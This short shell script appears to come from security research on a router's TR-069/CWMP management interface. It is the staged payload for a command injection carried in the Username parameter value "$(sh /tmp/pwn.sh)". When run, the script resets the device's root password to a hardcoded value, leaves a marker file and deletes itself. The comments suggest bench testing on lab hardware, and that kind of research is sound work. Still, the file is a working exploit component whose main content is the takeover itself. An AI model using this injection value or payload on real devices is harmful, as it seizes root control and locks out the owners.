#!/bin/sh
# staged_payload.sh - the on-device payload invoked by the CWMP Username
# value "$(sh /tmp/pwn.sh)". Stage it at /tmp/pwn.sh (mode 700) before the
# delivery session. The Username value stays 16 characters because the
# parameter rejects long values (findings/01).
#
# Edit ROOT_PW to taste before staging. After the delivery, this password is
# the ONLY working root password on the device - the bench bootstrap
# password is replaced by it.

ROOT_PW="JioRoot2026"

(echo "$ROOT_PW"; echo "$ROOT_PW") | passwd root
touch /tmp/TR069_ONLY_VIA_CWMP
rm -f /tmp/pwn.sh
